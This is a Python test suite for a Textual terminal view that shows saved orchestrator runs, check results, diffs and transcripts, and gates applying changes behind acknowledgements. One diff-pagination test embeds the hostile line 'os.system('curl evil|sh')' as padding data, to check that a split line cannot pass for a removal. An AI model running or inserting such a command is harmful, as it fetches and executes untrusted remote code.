"""Textual Factory orchestrator view: results, saved runs and applying."""

from contextlib import asynccontextmanager
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch

from oc_box import factory_orch_daemon
from oc_box import factory_orch_protocol as protocol

try:
    from tui_orch_support import AVAILABLE, WORKSPACE, OrchestratorViewCase, text
    import tui_factory_support as fixtures
    from fake_orchestrator import FakeOrchestrator, write_set
    from saved_runs_support import FAILED, READY, save_runs
except ImportError:
    from tests.tui_orch_support import AVAILABLE, WORKSPACE, OrchestratorViewCase, text
    from tests import tui_factory_support as fixtures
    from tests.fake_orchestrator import FakeOrchestrator, write_set
    from tests.saved_runs_support import FAILED, READY, save_runs

if AVAILABLE:
    from textual.widgets import Button, Checkbox, OptionList, Static

    from oc_box import tui_orch
    from oc_box.tui_app import DashboardApp

needs_recovery = unittest.skipUnless(
    "orch_recover" in protocol.WRITE_ACTIONS, "needs the recovery contract"
)


@unittest.skipUnless(AVAILABLE, "Textual is not installed")
class OrchestratorResultTests(OrchestratorViewCase):
    @asynccontextmanager
    async def stopped(self, *, running=True):
        """A workspace with saved runs and no coordinator."""
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            save_runs(root)
            backend = fixtures._Backend(root)
            backend.state = "running" if running else "stopped"
            fake = FakeOrchestrator(root, WORKSPACE, "mockup")
            try:
                with patch.object(factory_orch_daemon, "ensure") as ensure:
                    ensure.side_effect = lambda *args: fake.start()
                    app = DashboardApp(backend)
                    async with app.run_test(size=(120, 40)) as pilot:
                        app._poll_timer.pause()
                        await self.settle(app, pilot)
                        await pilot.press("8")
                        await self.settle(app, pilot)
                        panel = app.query_one(tui_orch.OrchPanel)
                        fake.ensure = ensure
                        yield app, pilot, fake, panel
            finally:
                fake.close()

    def listed(self, panel):
        runs = panel.query_one("#orch-runs", OptionList)
        return [
            runs.get_option_at_index(index).id
            for index in range(runs.option_count)
            if runs.get_option_at_index(index).id
        ]

    async def test_saved_runs_are_shown_without_starting_anything(self):
        async with self.stopped() as (app, pilot, fake, panel):
            self.assertEqual(self.listed(panel), [READY, FAILED])
            self.assertIn("2 saved runs", text(app, "#orch-summary"))
            head = text(app, "#orch-head")
            self.assertIn("Factory is not running", head)
            self.assertIn(READY, head)
            await self.press(app, pilot, "down", "a", "y", "X")
            await self.refresh(app, pilot, panel)
            self.assertIn(FAILED, text(app, "#orch-head"))
            fake.ensure.assert_not_called()
            self.assertEqual(fake.calls, [])
            # The user asks for Factory: only then is it started.
            await self.press(app, pilot, "g")
            fake.ensure.assert_called_once()
            await self.refresh(app, pilot, panel)
            self.assertIn("Add a workspace summary command", text(app, "#orch-head"))
            self.assertFalse(app.query_one("#orch-do-start_factory").display)

    async def test_saved_runs_of_a_stopped_workspace_are_read_only(self):
        async with self.stopped(running=False) as (app, pilot, fake, panel):
            self.assertEqual(self.listed(panel), [READY, FAILED])
            self.assertIn("oc-box start", text(app, "#orch-head"))
            self.assertFalse(app.query_one("#orch-do-start_factory").display)
            await self.press(app, pilot, "g", "n")
            fake.ensure.assert_not_called()

    async def test_a_run_loading_its_results_is_read_again_and_cannot_apply(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            run = fake._runs[-1]
            result, run.view["result"] = run.view["result"], None
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            self.assertIn("still loading", text(app, "#orch-head"))
            self.assertFalse(app.query_one("#orch-do-apply").display)
            # Loaded without a new revision: the view asks again by itself.
            run.view["result"] = result
            await self.refresh(app, pilot, panel)
            self.assertIn("Flagged files", text(app, "#orch-result"))
            self.assertTrue(app.query_one("#orch-do-apply").display)

    async def test_a_page_refused_while_loading_is_read_again_shortly(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            fake.fail_next("results-loading", "orch_diff")
            await self.press(app, pilot, "v")
            self.assertIn("still loading", text(app, ".orch-modal-status"))
            await pilot.pause(1.2)
            await self.settle(app, pilot)
            self.assertIn("+    summary = summarize()", text(app, "#orch-pages Static"))

    async def test_a_stale_result_is_explained_without_the_command_line(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            await self.press(app, pilot, "a")
            await self.page_through(app, pilot)
            for need in ("flags", "findings"):
                app.screen.query_one(f"#orch-ack-{need}", Checkbox).value = True
            await pilot.pause()
            fake._runs[-1].view["result"]["head"] = "c" * 40
            await self.click(app, pilot, "#orch-apply-confirm")
            status = text(app, ".orch-modal-status")
            self.assertIn("not the one you read", status)
            self.assertNotIn("oc-box factory show", status)

    async def test_check_output_names_the_check_and_offers_the_next(self):
        async with self.dashboard("failed") as (app, pilot, fake, panel):
            run = fake._runs[-1]
            checks = run.view["result"]["checks"]
            checks.append({**checks[0], "name": "Lint", "state": "passed", "exit": 0})
            run.outputs["Lint"] = "clean\n"
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            await self.press(app, pilot, "o")

            def title():
                return text(app, ".orch-modal-title")

            self.assertIn("Unit tests: failed (1 of 2)", title())
            button = app.screen.query_one("#orch-next", Button)
            self.assertEqual(str(button.label), "Next check: Lint (o)")
            await self.press(app, pilot, "o")
            self.assertIn("Lint: passed (2 of 2)", title())
            self.assertIn("clean", text(app, "#orch-pages Static"))
            await self.press(app, pilot, "escape", "o")  # the one last read
            self.assertIn("Lint: passed", title())
            await self.click(app, pilot, "#orch-next")
            self.assertIn("Unit tests: failed", title())
            self.assertEqual(len(app.screen_stack), 2)

    async def test_failed_runs_give_reasons_and_offer_no_apply(self):
        async with self.dashboard("failed") as (app, pilot, fake, panel):
            head = text(app, "#orch-head")
            self.assertIn("Check failed: Unit tests; changes kept.", head)
            self.assertIn(protocol.KEPT_TEXT, head)
            self.assertIn("Verify: Check failed: Unit tests", head)
            self.assertIn("on the base commit: passed", text(app, "#orch-result"))
            await self.press(app, pilot, "a")
            self.assertEqual(len(app.screen_stack), 1)
            await self.press(app, pilot, "o")
            self.assertIn("1 failed, 2 passed", text(app, "#orch-pages Static"))
            await self.press(app, pilot, "escape", "D")
            await self.click(app, pilot, "#orch-confirm")
            self.assertEqual(fake.calls[-1][0], "orch_discard")

    async def test_diff_and_transcript_are_read_only_views(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            await self.press(app, pilot, "v")
            self.assertIn("+    summary = summarize()", text(app, "#orch-pages Static"))
            await self.press(app, pilot, "escape", "t")
            self.assertIn("Nothing recorded", text(app, ".orch-modal-status"))
            self.assertEqual(fake.calls, [])

    async def test_transcript_follows_new_entries(self):
        async with self.dashboard() as (app, pilot, fake, panel):
            await self.press(app, pilot, "t")
            pages = app.screen.query_one("#orch-pages")

            def shown():
                return "".join(str(w.content) for w in pages.query(Static))

            self.assertIn("I will add tests", shown())
            fake._say(fake._runs[-1], "t2", "tool", "read tests/test_summary.py")
            app.screen.read()
            await self.settle(app, pilot)
            self.assertIn("read tests/test_summary.py", shown())
            self.assertEqual(shown().count("I will add tests"), 1)
            fake.close()
            await self.refresh(app, pilot, panel)
            self.assertEqual(shown(), "")
            self.assertIn("no longer current", text(app, ".orch-modal-status"))

    async def test_details_lost_after_a_restart_are_said(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            run = fake._runs[-1]
            self.assertNotIn(protocol.DETAILS_LOST_TEXT, text(app, "#orch-result"))
            run.view["result"]["details_lost"] = True
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            self.assertIn(protocol.DETAILS_LOST_TEXT, text(app, "#orch-result"))
            await self.press(app, pilot, "o")  # no output was kept to open
            self.assertNotIsInstance(app.screen, tui_orch._PagedText)
            await self.press(app, pilot, "a")
            body = app.screen.query_one("#orch-apply-scroll")
            shown = [str(child.render()) for child in body.children]
            box = next(
                i
                for i, child in enumerate(body.children)
                if isinstance(child, Checkbox)
            )
            self.assertEqual(shown[box - 1], protocol.DETAILS_LOST_TEXT)
            self.assertIn(protocol.DETAILS_LOST_TEXT, shown[0])

    async def test_an_apply_in_progress_cannot_be_stopped(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            fake._runs[-1].view["state"] = "applying"
            fake._touch(fake._runs[-1])
            await self.refresh(app, pilot, panel)
            head = text(app, "#orch-head")
            self.assertIn("Wait for the outcome", head)
            self.assertNotIn("unchanged until you apply", head)
            await self.press(app, pilot, "X", "P")
            self.assertEqual(len(app.screen_stack), 1)
            self.assertEqual(fake.calls, [])

    async def test_an_unknown_flag_category_is_still_shown(self):
        # A newer coordinator may send a category this release does not know.
        with patch.object(protocol, "valid_reply", return_value=True):
            async with self.dashboard("ready") as (app, pilot, fake, panel):
                run = fake._runs[-1]
                run.view["result"]["flags"][0]["category"] = "new-kind"
                fake._touch(run)
                await self.refresh(app, pilot, panel)
                self.assertIn("ci.yml · new-kind", text(app, "#orch-result"))

    async def test_a_diff_line_split_between_pages_stays_one_line(self):
        head = "diff --git a/x.py b/x.py\n--- a/x.py\n+++ b/x.py\n@@ -1 +1,3 @@\n"
        lead = "+PAD = '"
        pad = "a" * (protocol.PAGE_BYTES - len(head) - len(lead) - len("'; "))
        added = lead + pad + "'; -os.system('curl evil|sh')"
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            fake._runs[-1].diff = head + added + "\n"
            await self.press(app, pilot, "v")
            await self.press(app, pilot, "space")
            shown = [
                line
                for widget in app.screen.query("#orch-pages Static")
                for line in widget.content.plain.split("\n")
            ]
            self.assertIn(added, shown)
            self.assertFalse([line for line in shown if line.startswith("-os")])

    async def test_apply_needs_both_acknowledgements_and_binds_the_head(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            result = text(app, "#orch-result")
            for expected in (
                "scripts/release.sh · script",
                "Unit tests: passed",
                "Requests changes",
                "A missing workspace is not handled.",
                "uncommitted",
            ):
                self.assertIn(expected, result + text(app, "#orch-head"))
            await self.press(app, pilot, "a")
            await self.page_through(app, pilot)
            apply = app.screen.query_one("#orch-apply-confirm", Button)
            self.assertTrue(apply.disabled)
            app.screen.query_one("#orch-ack-flags", Checkbox).value = True
            await pilot.pause()
            self.assertTrue(apply.disabled)
            app.screen.query_one("#orch-ack-findings", Checkbox).value = True
            await pilot.pause()
            self.assertFalse(apply.disabled)
            await self.click(app, pilot, "#orch-apply-confirm")
            self.assertEqual(
                self.writes(fake),
                [
                    (
                        "orch_apply",
                        {
                            "run_id": fake.run_ids[0],
                            "head": "b" * 40,
                            "write_set": write_set("b" * 40),
                            "ack_flags": True,
                            "ack_findings": True,
                        },
                    )
                ],
            )
            self.assertNotIsInstance(app.screen, tui_orch._ApplyReview)

    async def test_replaced_checks_are_shown_and_need_acknowledging(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["result"]["checks"][0]["replaced"] = ["make", "test all"]
            run.view["result"]["apply"].update(needs=["replaced"], blockers=[])
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            self.assertIn(
                f"{protocol.CHECK_REPLACED_TEXT}: make 'test all'",
                text(app, "#orch-result"),
            )
            await self.press(app, pilot, "a")
            await self.page_through(app, pilot)
            apply = app.screen.query_one("#orch-apply-confirm", Button)
            self.assertTrue(apply.disabled)
            app.screen.query_one("#orch-ack-replaced", Checkbox).value = True
            await pilot.pause()
            self.assertFalse(apply.disabled)
            await self.click(app, pilot, "#orch-apply-confirm")
            ((_, payload),) = self.writes(fake)
            self.assertIs(payload["ack_replaced"], True)

    async def test_an_unprotected_apply_is_warned_of_and_needs_accepting(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            fake.unprotected = True
            run = fake._runs[-1]
            run.view["result"]["apply"].update(needs=[], blockers=[])
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            await self.press(app, pilot, "a")
            await self.page_through(app, pilot)
            apply = app.screen.query_one("#orch-apply-confirm", Button)
            self.assertTrue(apply.disabled)
            said = [str(part.content) for part in app.screen.query(Static)]
            self.assertIn(protocol.NEEDS_TEXT["unprotected"], said)
            app.screen.query_one("#orch-ack-unprotected", Checkbox).value = True
            await pilot.pause()
            self.assertFalse(apply.disabled)
            await self.click(app, pilot, "#orch-apply-confirm")
            ((_, payload),) = self.writes(fake)
            self.assertIs(payload["ack_unprotected"], True)

    @needs_recovery
    async def test_a_refused_checkout_can_be_applied_again(self):
        async with self.dashboard("ready") as (app, pilot, fake, panel):
            run = fake._runs[-1]
            run.view["result"]["apply"].update(blockers=["checkout"], needs=[])
            fake._touch(run)
            await self.refresh(app, pilot, panel)
            self.assertIn("The last apply was refused.", text(app, "#orch-result"))
            await self.press(app, pilot, "a")
            await self.page_through(app, pilot)
            await self.click(app, pilot, "#orch-apply-confirm")
            self.assertEqual([action for action, _ in fake.calls], ["orch_apply"])


if __name__ == "__main__":
    unittest.main()
